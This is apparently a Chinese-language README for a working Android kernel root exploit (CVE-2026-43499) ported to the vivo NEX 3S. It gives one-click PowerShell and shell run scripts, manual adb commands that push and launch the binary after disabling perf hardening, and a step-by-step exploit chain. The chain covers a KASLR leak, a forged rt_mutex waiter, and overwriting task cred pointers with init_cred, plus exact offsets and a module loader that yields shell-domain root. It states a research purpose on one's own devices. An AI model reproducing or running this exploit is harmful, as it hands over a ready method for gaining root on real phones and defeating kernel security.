# GhostLock-PD1950

**CVE-2026-43499 在 vivo NEX 3S（PD1950 / V1950A，Android 10，kernel 4.19.81-perf+）上的可运行移植。**

本仓库是在 Redmi K40（alioth，4.19.157）公开 GhostLock 实现基础上，为 PD1950 重新标定栈几何、偏移和运行时发现步骤后的实机 PoC。它在 2026-12-23 的真实设备上完成了完整写入链，取得一致的内核域 `uid=euid=0`、全能力凭据。

> 仅支持表中所列精确固件/构建。其他构建请按 [docs/TECHNICAL.md](docs/TECHNICAL.md) 重新标定；硬套偏移可能直接重启设备。

## SukiSU 模块一键 PoC（当前进度）

在原始 GhostLock 内核域 root PoC 之上，本仓库已追加从普通 adb shell 一键加载 SukiSU PD1950 模块并取得 **shell 域 root** 的脚本与固定 payload：

```powershell
cd E:\workspace\nex3s_ksu\repo
powershell -NoProfile -ExecutionPolicy Bypass -File .\scripts\run_sukisu.ps1 -Adb D:\adb\adb.exe
```

成功终点：

```text
echo id | /data/local/tmp/ksud debug su
uid=0(root) gid=0(root) groups=0(root) context=u:r:shell:s0
```

该脚本会校验 payload 哈希、部署 GhostLock/handoff/ksud/模块、等待 `kernelsu ... - Live`、执行并验证 `ksud debug su`；失败自动重启重试。详见 [docs/SUKISU_POC.md](docs/SUKISU_POC.md) 与 [docs/HANDOFF.md](docs/HANDOFF.md)。当前尚未打通标准 `su -c id`、`u:r:ksu:s0` 域或 SukiSU 管理器 UI。

## 已验证目标

| 项 | 值 |
|---|---|
| 机型 | vivo NEX 3S / V1950A / PD1950 |
| SoC | Snapdragon 865（SM8250，8 核） |
| Android | 10 / SDK 29 |
| 内核 | `4.19.81-perf+ #1 SMP PREEMPT Mon Apr 28 00:30:56 CST 2025 aarch64` |
| 编译器 | clang 8.0.12 |
| 固件 | `PD1950_A_7.9.35` |
| 起始权限 | adb shell，`uid=2000`，`u:r:shell:s0` |
| 实测结果 | `uid=0 euid=0`，`CapPrm/CapEff/CapBnd=0000003fffffffff`，`u:r:kernel:s0` |

## 实机结果

成功进程最终在进程内执行 `getuid()`、`geteuid()`，并把结果编码进线程名：

```text
# cat /proc/11037/comm
R0_0

# grep -E '^(Name|Uid|Cap)' /proc/11037/status
Name:   R0_0
Uid:    0   0   4294967279  0
CapInh: 0000000000000000
CapPrm: 0000003fffffffff
CapEff: 0000003fffffffff
CapBnd: 0000003fffffffff
CapAmb: 0000000000000000

# cat /proc/11037/attr/current
u:r:kernel:s0
```

`R0_0` 表示进程内真实的 `getuid()==0` 且 `geteuid()==0`，不是仅 `/proc` 的显示字段。PID 每次运行不同；一次实际运行的证据摘录见 [docs/EVIDENCE.md](docs/EVIDENCE.md)。

> `Uid` 第二/第三个字段可能显示异常值：写入原语附带写会污染 `init_cred+8` 的 gid/suid 字段。真实 uid、effective uid 与 fsuid 均为 0；`getuid/geteuid` 已实测为 0，且有效 capabilities 为完整 `0x3fffffffff`。这是本轮临时 root 的已知附带损伤。

## 一键运行

### Windows PowerShell

要求：`adb` 在 PATH 中，手机已授权 USB 调试，系统为上述精确固件。

```powershell
.\scripts\run_exploit.ps1 -Retries 3
```

指定设备：

```powershell
.\scripts\run_exploit.ps1 -Serial fe07f865 -Retries 3
```

脚本会：

1. 每次尝试前检查/等待 `sys.boot_completed=1`；
2. push `bin/ghostlock-pd1950` 到 `/data/local/tmp/gl12_nex` 并校验 SHA-256；
3. `setprop security.perf_harden 0`；
4. 后台启动 `gl12_nex fullroot`；
5. 轮询 `/proc/<pid>/comm`，看到 `R0_0` 即报告 root 成功并打印 `/proc/<pid>/status` 的关键字段；
6. 失败或超时且 `-Retries` 未耗尽时 `adb reboot`、等待开机再试。

成功后脚本**不会杀死进程**。主进程停在 `pause()`，W/T1/T2 线程仍在内核中保留残余对象；重启即可清理。

### Linux / macOS

```bash
chmod +x scripts/run_exploit.sh
ADB=adb SERIAL=fe07f865 RETRIES=3 ./scripts/run_exploit.sh
```

### 手动运行

```bash
adb -s fe07f865 push bin/ghostlock-pd1950 /data/local/tmp/gl12_nex
adb -s fe07f865 shell 'chmod 755 /data/local/tmp/gl12_nex; setprop security.perf_harden 0'
adb -s fe07f865 shell 'nohup /data/local/tmp/gl12_nex fullroot >/dev/null 2>&1 & echo launched'

# 稍后：
adb -s fe07f865 shell 'for P in $(pidof gl12_nex); do echo $P $(cat /proc/$P/comm 2>/dev/null); done'
```

看到 `<pid> R0_0` 即成功。若看到 `R2000_2000`，表示 `real_cred` stage 成功但 `cred` stage 在重试后仍未命中；需要重启再试。

## 运行模式与判据

`gl12_nex` 内置多个用于验证和调试的模式：

| 模式 | 行为 | 预期结果 |
|---|---|---|
| `fullroot` | 两 stage 写 `real_cred`，重试写 `cred` | 成功进程 comm=`R0_0` |
| `zerocomm` | 零写形状 `*(main->comm)=0` | 存活，comm 全零 |
| `writetest` | 把可写 W-stack 指针写入 main->comm | comm 字节等于该指针小端值 |
| `initptr` | 把 `init_cred` 指针写入 main->comm | comm 字节等于 `init_cred` 地址字节 |
| `spinreal` | 仅写 `main->real_cred=init_cred` 后 pause | 外部 `/proc/status` Uid 0、全 caps |
| `schedw` | 直接 `sched_setscheduler(W)` + HB perf/stack 诊断 | 调试重试循环 |
| `leak` | 只读 slide/current 泄漏 | 不触发写 |

正常用户只需 `fullroot`。其余模式用于回归和二次开发。

## 利用链概要

```text
security.perf_harden=0（Android 10 框架开关，非漏洞）
  │
  ├─ perf sample IP 热点投票 → KASLR slide
  ├─ perf sample x23 @ prepare_creds 窗口 → current task_struct
  ├─ W 线程自采样 x31 多数票 → W 的 16 KiB 内核栈基址
  │
  ├─ 原版 alioth 五线程：W / H / T1 / T2 / H_B
  │    W 超时回滚 → CVE-2026-43499 的错误 pi_blocked_on 清理
  │
  ├─ W 返回后调用 setsockopt(MCAST_BLOCK_SOURCE)
  │     do_ip_setsockopt 先 raw copy 0x108 字节，再因 family 校验返回 -99
  │     复制的目标栈槽正是悬空 rt_mutex_waiter
  │     stamp 后禁止任何 syscall，避免覆盖伪造 waiter
  │
  ├─ fake rt_mutex 放在本次 stamp 已经清零的 W-0x60 栈缓冲
  │     owner==0，waiter.task=真实 init_task
  │
  ├─ HB 调 FUTEX_LOCK_PI(Bf) → rt_mutex_adjust_prio_chain 消费伪造 waiter
  │     rb_erase_cached 将“写入值”写到目标地址
  │
  ├─ stage 1: *(main->real_cred = main+0x7d0) = &init_cred
  └─ stage 2: *(main->cred = main+0x618) = &init_cred（重试至多3次）
```

PD1950 的关键实测常量：

| 常量 | 值 | 依据 |
|---|---:|---|
| `WAITER_DEPTH` | `0x320` | do_futex SP depth `0x400`，waiter=`sp+0xe0` |
| `STAMP_DEPTH` | `0x3a0` | do_ip_setsockopt SP depth `0x3c0`，buf=`sp+0x20` |
| stamp buffer→waiter | `0x80` | `0x3a0 - 0x320` |
| `W` | `stack_base+0x3ce0` | HB perf `x25` 实测 |
| fake_lock | `stack_base+0x3c80` | `W-0x60`，stamp 后明确为零 |
| `init_cred` offset | `0x23b6d30` | 重定位/能力模式/跨项目结果交叉验证 |
| `TASK_REAL_CRED` | `0x7d0` | 反汇编/外部 `/proc` 效果实测 |
| `TASK_CRED` | `0x618` | `__arm64_sys_getuid` 读取 `[sp_el0_task+0x618]` |

完整技术细节、反汇编片段、失败路径和最终修复见 [docs/TECHNICAL.md](docs/TECHNICAL.md)。

## 关键移植修正

仅复制 alioth 常量不能工作，本移植确认并修复了以下差异：

1. **PD1950 的栈深度不同**
   - alioth `WAITER_DEPTH=0x328`；PD1950 实测为 `0x320`。
2. **current 泄漏方式**
   - alioth 的 `__schedule` `x25/x20` 方法在 PD1950 不成立（会拿到内核镜像地址）；
   - 改为 perf 采样 `prepare_creds+0x34..+0x124` 的 `x23`（`mrs x23,sp_el0`）。
3. **MCAST_BLOCK_SOURCE 的 family 重叠**
   - PD1950 `delta=0x80`，`W_RIGHT` 落在 `buf+0x88`，与第二个 `AF_INET` family 校验重叠，setsockopt 返回 `-99`；
   - `do_ip_setsockopt` 的 `__arch_copy_from_user` 在 family 校验前已复制完整 0x108 字节，因此 stamp 仍有效。
4. **stamp 后不能再有 syscall**
   - 开发期在 stamp 后加过一次 `mark("raw-stamp-done")`，会让 W 再进内核写日志并覆盖伪造 waiter；
   - 最终路径在 stamp 返回后只做用户态 atomic store/spin。
5. **fake lock 位置**
   - `stack_base+0x100` 在 PD1950 不保证为零，导致 `qspin_trylock` 永久重试；
   - `W+0x18` 的 owner 非零布局在 HB 消费时复位；
   - 最终使用 `W-0x60=stack_base+0x3c80`，这是 raw stamp 明确清零的 0x20 字节，且不与 waiter 树字段重叠。
6. **写入方向**
   - PD1950 实例实测 `parent_color=V, rb_right=X, rb_left=0` 得到 `*(X)=V`，附带写 `*(V+8)=X`；
   - 先用 `comm` 零写、指针写、`init_cred` 指针写三个 oracle 验证，再做 cred 替换。

## 已知限制与风险

- **仅适用于精确目标构建**：其他 PD1950 固件/内核版本必须先重做偏移和栈测量。
- **概率性**：漏洞触发和写落地并非每轮必中；成功通常需要多次干净重启。`fullroot` 对第二个 stage 最多自动重试3次，外层重试由运行脚本控制。
- **临时 root**：不修改磁盘，不改 boot，重启后消失。
- **不是交互式 root shell**：成功进程处于 `u:r:kernel:s0`，SELinux kernel 域禁止 shell_exec、写 `/data/local/tmp` 等。主要用途是取得可控的 root 凭据；可在此进程内继续执行 root C 代码/syscall。
- **附带写污染**：写 `real_cred`/`cred` 时附带写会改坏 `init_cred` 的 gid/suid/saved uid 字段；真实/有效/fs uid 为 0 且全 caps 有效。不要假设 `/proc/status` 四个 Uid 字段全为正常 0。
- **主进程成功后不能依赖 stdout 日志**：进入 kernel 域后写 `/data/local/tmp` 受 SELinux 拒绝，最终成功以外部读取 `/proc/<pid>/comm == R0_0` 为准。
- **残余线程/危险对象**：成功后主进程 pause，W/T1/T2 等可能保留；下一次使用前重启设备。
- **未加载 KernelSU 模块/未交付可授权 su**：目标 `CONFIG_MODULE_SIG_FORCE=y`，kernel 域也被 SELinux 限制；本仓库交付的是 GhostLock 的临时内核域 root，不包含 SukiSU/KernelSU LKM。
- **需要 `security.perf_harden=0`**：Android 10 的框架开关，adb shell 可设置，重启后恢复。不是漏洞。

## 与 CVE-2026-143204 / UAR 配套研究的关系

本仓库来自同一台 PD1950 上的组合研究：

- **最终一键 `fullroot` 是纯 GhostLock 路径**：运行时不需要 UAR 进程、root daemon、helper 或任何用户态 root shell；只从 adb shell uid2000 开始。
- 开发过程中同设备另一条独立路径 **CVE-2026-143204（UAR）** 取得了内核域 root 和 fake-shell euid0，并提供了跨项目交叉验证：
  - 独立确认 `init_cred`、`selinux_state`、`install_exec_creds` 的 PD1950 链接地址；
  - kernel 域 root 的 `/proc/self/stack` 可读、kallsyms/tracefs/BPF/panic sysctl 等接口被 SELinux 拒绝的负结果，帮助排除了无效观测路线；
  - 其 `__sock_wfree` 非致命 oracle 与 uid0 daemon 说明了同一目标上可观测性的边界。
- UAR 的源码、kernel-domain root 进程、fake-shell daemon 和 helper **不包含在本发布目录**，也不是本 PoC 的运行时依赖。本仓库只包含 GhostLock PD1950 适配代码、二进制、构建/运行脚本与文档。

## 仓库结构

```text
ghostlock-pd1950/
├── README.md
├── LICENSE                       GPL-2.0（继承上游 GhostLock）
├── NOTICE.md                     上游归属与 PD1950 修改说明
├── VERSION
├── SHA256SUMS
├── bin/
│   ├── ghostlock-pd1950          已编译 ARM64 PoC
│   └── stackprobe_nex            PD1950 栈几何只读探针
├── src/
│   ├── gl12_pd1950.c             完整源码（含 fullroot 与诊断模式）
│   └── target_pd1950.h           PD1950 偏移与栈常量
├── scripts/
│   ├── run_exploit.ps1           Windows 一键运行/重试
│   ├── run_exploit.sh            Linux/macOS 一键运行/重试
│   ├── build.ps1                 使用 Android NDK 重建
│   └── build.sh
├── tools/
│   └── stackprobe_nex.c          只读 perf 栈探针源码
└── docs/
    ├── TECHNICAL.md              原理、常量、失败路径与最终修复
    └── EVIDENCE.md               最终成功与关键 oracle 实机摘录
```

## 重建

需要 Android NDK（r26+ / r29 均可）的 `aarch64-linux-android29-clang`：

```powershell
$env:ANDROID_NDK_HOME = 'C:\Android\Sdk\ndk\29.0.13113456'
.\scripts\build.ps1
```

```bash
export ANDROID_NDK_HOME=$HOME/Android/Sdk/ndk/29.0.13113456
./scripts/build.sh
```

输出到 `build/ghostlock-pd1950` 与 `build/stackprobe_nex`。

## 许可与归属

本仓库是 GPL-2.0 衍生作品，基于 VastCoreOS3/GhostLock_CVE_2026-43499-4.19_alioth 的 `gl12.c` 及上游 GhostLock 工作。详细上游链、修改范围见 [NOTICE.md](NOTICE.md) 与 [LICENSE](LICENSE)。

## 研究用途

本项目用于自有设备的内核安全研究、漏洞复现与防御验证。它会触发内核 UAF/内存写入并导致部分尝试重启、数据目录损坏或系统不稳定；运行前备份重要数据，并在每次重启后重新 push 与核对哈希。
